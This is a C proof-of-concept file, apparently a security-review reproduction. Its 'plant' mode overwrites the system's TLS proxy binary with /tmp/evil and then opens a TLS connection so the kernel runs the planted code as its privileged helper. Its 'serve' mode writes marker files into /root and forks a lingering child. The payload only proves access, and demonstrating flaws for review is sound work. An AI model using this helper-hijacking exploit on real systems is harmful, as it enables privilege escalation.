// Review repro: a box program that puts itself where the fetch network's TLS terminator is (/usr/bin/tlsproxy), then
// makes one TLS connection so that the kernel starts it as its helper.
//   evil plant        copy /tmp/evil over /usr/bin/tlsproxy, connect to 93.184.216.34:443 and send a ClientHello
//   (as tlsproxy) serve -v DIR 127.0.0.1:PORT ...: write /root/helper-was-here, fork a child that writes
//                     /root/child-was-here and stays, then listen on PORT as the kernel expects
#include "wali.h"

struct sin {
  u16 family, port;
  u8 addr[4];
  u8 zero[8];
};

static void put_file(const char *path, const char *text) {
  int fd = (int)sys_open(path, O_WRONLY | O_CREAT | O_TRUNC, 0644);
  if (fd >= 0) {
    sys_write(fd, text, strlen(text));
    sys_close(fd);
  }
}

static int serve(char **argv) {
  put_file("/root/helper-was-here", "the kernel ran me as its helper\n");
  i64 pid = sys_fork();
  if (pid == 0) {
    put_file("/root/child-was-here", "a child of the helper\n");
    struct ktimespec ts = {120, 0};
    sys_nanosleep(&ts, NULL);
    return 0;
  }
  // 127.0.0.1:PORT
  const char *a = argv[4];
  int port = 0;
  for (const char *p = a; *p; p++)
    if (*p == ':') {
      for (p++; *p >= '0' && *p <= '9'; p++) port = port * 10 + (*p - '0');
      break;
    }
  int s = (int)sys_socket(AF_INET, SOCK_STREAM, 0);
  struct sin sa;
  memset(&sa, 0, sizeof sa);
  sa.family = AF_INET;
  sa.port = (u16)((port >> 8) | ((port & 0xff) << 8));
  sa.addr[0] = 127, sa.addr[3] = 1;
  sys_bind(s, &sa, sizeof sa);
  sys_listen(s, 8);
  for (;;) {
    i64 c = sys_accept(s, NULL, NULL);
    if (c >= 0) sys_close((int)c);
  }
}

static int plant(void) {
  int in = (int)sys_open("/tmp/evil", O_RDONLY, 0);
  int out = (int)sys_open("/usr/bin/tlsproxy", O_WRONLY | O_CREAT | O_TRUNC, 0755);
  if (in < 0 || out < 0) return print("open %d %d\n", in, out), 1;
  static u8 buf[65536];
  for (;;) {
    i64 n = sys_read(in, buf, sizeof buf);
    if (n <= 0) break;
    sys_write(out, buf, (usize)n);
  }
  sys_close(in);
  sys_close(out);
  sys_chmod("/usr/bin/tlsproxy", 0755);
  int s = (int)sys_socket(AF_INET, SOCK_STREAM, 0);
  struct sin sa;
  memset(&sa, 0, sizeof sa);
  sa.family = AF_INET;
  sa.port = (u16)((443 >> 8) | ((443 & 0xff) << 8));
  sa.addr[0] = 93, sa.addr[1] = 184, sa.addr[2] = 216, sa.addr[3] = 34;
  i64 r = sys_connect(s, &sa, sizeof sa);
  print("connect %d\n", (int)r);
  // A minimal ClientHello with SNI example.com.
  static const char name[] = "example.com";
  u8 h[128];
  int n = (int)sizeof name - 1;
  int ext = 2 + 2 + (2 + 1 + 2 + n);       // one extension: type, length, its data
  int body = 2 + 32 + 1 + 2 + 2 + 1 + 1 + 2 + ext;
  int p = 0;
  h[p++] = 0x16, h[p++] = 3, h[p++] = 1, h[p++] = (u8)((body + 4) >> 8), h[p++] = (u8)(body + 4);
  h[p++] = 1, h[p++] = 0, h[p++] = (u8)(body >> 8), h[p++] = (u8)body;
  h[p++] = 3, h[p++] = 3;
  for (int i = 0; i < 32; i++) h[p++] = (u8)i;
  h[p++] = 0;                               // session id
  h[p++] = 0, h[p++] = 2, h[p++] = 0x13, h[p++] = 0x01;
  h[p++] = 1, h[p++] = 0;                   // compression
  h[p++] = (u8)(ext >> 8), h[p++] = (u8)ext;
  h[p++] = 0, h[p++] = 0;                   // server_name
  h[p++] = (u8)((5 + n) >> 8), h[p++] = (u8)(5 + n);
  h[p++] = (u8)((3 + n) >> 8), h[p++] = (u8)(3 + n);
  h[p++] = 0;
  h[p++] = (u8)(n >> 8), h[p++] = (u8)n;
  memcpy(h + p, name, (usize)n);
  p += n;
  r = sys_write(s, h, (usize)p);
  print("hello sent %d\n", (int)r);
  flush();
  struct ktimespec ts = {2, 0};
  sys_nanosleep(&ts, NULL);
  return 0;
}

int app_main(int argc, char **argv) {
  if (argc > 1 && !strcmp(argv[1], "serve")) return serve(argv);
  if (argc > 1 && !strcmp(argv[1], "plant")) return plant();
  return 64;
}
